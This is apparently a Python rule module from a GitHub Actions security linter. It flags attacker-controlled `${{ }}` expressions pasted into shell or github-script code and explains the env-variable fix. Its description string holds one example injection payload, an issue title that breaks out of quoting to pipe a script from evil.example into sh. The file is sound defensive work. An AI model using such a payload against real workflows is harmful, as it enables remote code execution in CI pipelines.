from __future__ import annotations

from collections import Counter
from collections.abc import Iterator

from ..analysis import Analysis
from ..expressions import Call, Embedded, context_path, find_expressions, try_parse
from ..jscontext import CODE, js_contexts
from ..models import Finding, Severity
from ..workflow import Step, as_text
from ..yamlio import locate_in
from .base import Options, Rule, RuleInfo


def code_sinks(step: Step) -> Iterator[tuple[dict, str, str]]:
    """Places where `${{ }}` is pasted into code: (mapping, key, what kind of code)."""
    if isinstance(step.node.get("run"), str):
        yield step.node, "run", "shell script"
    ref = step.uses_ref
    is_github_script = ref is not None and ref.kind == "remote" and ref.slug == "actions/github-script"
    if is_github_script and isinstance(step.with_.get("script"), str):
        yield step.with_, "script", "JavaScript snippet (actions/github-script)"


def _json_encoded(embedded: Embedded, step: Step) -> bool:
    """Whether the expression's value is JSON: `toJSON(...)`, or a file list a step was told to emit as JSON."""
    node = try_parse(embedded.inner)
    if isinstance(node, Call) and node.name == "tojson":
        return True
    path = context_path(node) if node is not None else None
    if not path or len(path) != 4 or path[0] != "steps" or path[2] != "outputs" or not path[3].endswith("_files"):
        return False
    producer = next((s for s in step.job.steps if s.id and s.id.lower() == path[1]), None)
    ref = producer.uses_ref if producer is not None else None
    return ref is not None and ref.kind == "remote" and ref.slug == "dorny/paths-filter" \
        and str(producer.with_.get("list-files", "")).strip().lower() == "json"


def _inert(parent: dict, key: str, kind: str, step: Step) -> set[int]:
    """Start offsets of JSON-encoded expressions that cannot change the code around them.

    * JavaScript: a JSON value where an expression belongs is itself a valid, inert expression.
    * Shell: inside a quoted heredoc (`<< 'EOF'`) nothing is expanded, and JSON has no raw newlines, so it can
      never end the heredoc. Anywhere else in a shell script JSON is not inert: `$(...)` inside its
      double-quoted strings still runs.
    """
    script = parent[key]
    spans = find_expressions(script)
    if not any(_json_encoded(e, step) for e in spans):
        return set()  # nothing to prove inert: skip working out the quoting contexts
    if kind.startswith("JavaScript"):
        contexts, safe = js_contexts(script, spans), CODE
    else:
        shell = (as_text(step.node.get("shell")) or "bash").strip().split()[0].lower()
        if shell not in ("bash", "sh"):
            return set()
        from ..fix import sh_contexts  # fix imports the rules
        contexts, safe = sh_contexts(script, spans), "quoted-heredoc"
    return {e.start for e, where in zip(spans, contexts, strict=True) if where == safe and _json_encoded(e, step)}


class TemplateInjection(Rule):
    info = RuleInfo(
        id="AA001",
        name="template-injection",
        title="Untrusted input expanded into a script",
        default_severity=Severity.CRITICAL,
        summary="An attacker-controlled `${{ }}` expression is pasted into a `run:` script or github-script code.",
        hint='Pass the value through `env:` and reference it as "$VAR" in the script instead of using `${{ }}`.',
        description=(
            "GitHub evaluates `${{ ... }}` expressions *before* the shell (or Node.js, for actions/github-script) "
            "sees the script, by pasting the value into the source code. If that value comes from an issue title, "
            "a branch name, a commit message or any other field an outsider controls, they can close the quote and "
            "run their own commands, e.g. an issue titled `\"; curl -sSf https://evil.example/x | sh; echo \"`.\n\n"
            "actaudit follows the value through `env:` blocks, `$GITHUB_ENV`, step outputs, job outputs, matrices "
            "and the inputs of local reusable workflows and composite actions, and rates each finding by who can "
            "trigger the workflow: anyone (`issues`, `issue_comment`, `pull_request_target`, `workflow_run`, ...) is "
            "critical, while fork pull requests that run without secrets are medium."
        ),
        remediation=(
            "Hand the value to the script as an environment variable, which the shell treats as data:\n\n"
            "```yaml\n"
            "- name: Greet\n"
            "  env:\n"
            "    TITLE: ${{ github.event.issue.title }}\n"
            '  run: echo "New issue: $TITLE"\n'
            "```\n\n"
            "In actions/github-script, read the value from `context.payload` (or `process.env`) instead of "
            "interpolating it into the script."
        ),
        references=(
            "https://docs.github.com/en/actions/security-for-github-actions/security-guides/"
            "security-hardening-for-github-actions",
            "https://securitylab.github.com/resources/github-actions-untrusted-input/",
        ),
    )

    def check(self, analysis: Analysis, options: Options) -> Iterator[Finding]:
        doc = analysis.doc
        for step in analysis.steps():
            scope = analysis.scope(step)
            for parent, key, kind in code_sinks(step):
                seen: Counter[str] = Counter()
                inert = _inert(parent, key, kind, step)
                for embedded in find_expressions(parent[key]):
                    occurrence = seen[embedded.raw]
                    seen[embedded.raw] += 1
                    if embedded.start in inert:
                        continue
                    taints = scope.expression(embedded.inner)
                    if not taints:
                        continue
                    exposures = self.exposures(taints, analysis, None if step.job.composite else step.job, step)
                    position = locate_in(doc, parent, key, embedded.raw, occurrence)
                    yield self.taint_finding(
                        analysis,
                        position,
                        exposures,
                        f"`{embedded.raw}` is pasted into a {kind} before it runs. {exposures[0].reason}.",
                        sink=f"{kind} in {step.describe()} (line {position[0]})",
                        job=None if step.job.composite else step.job,
                    )
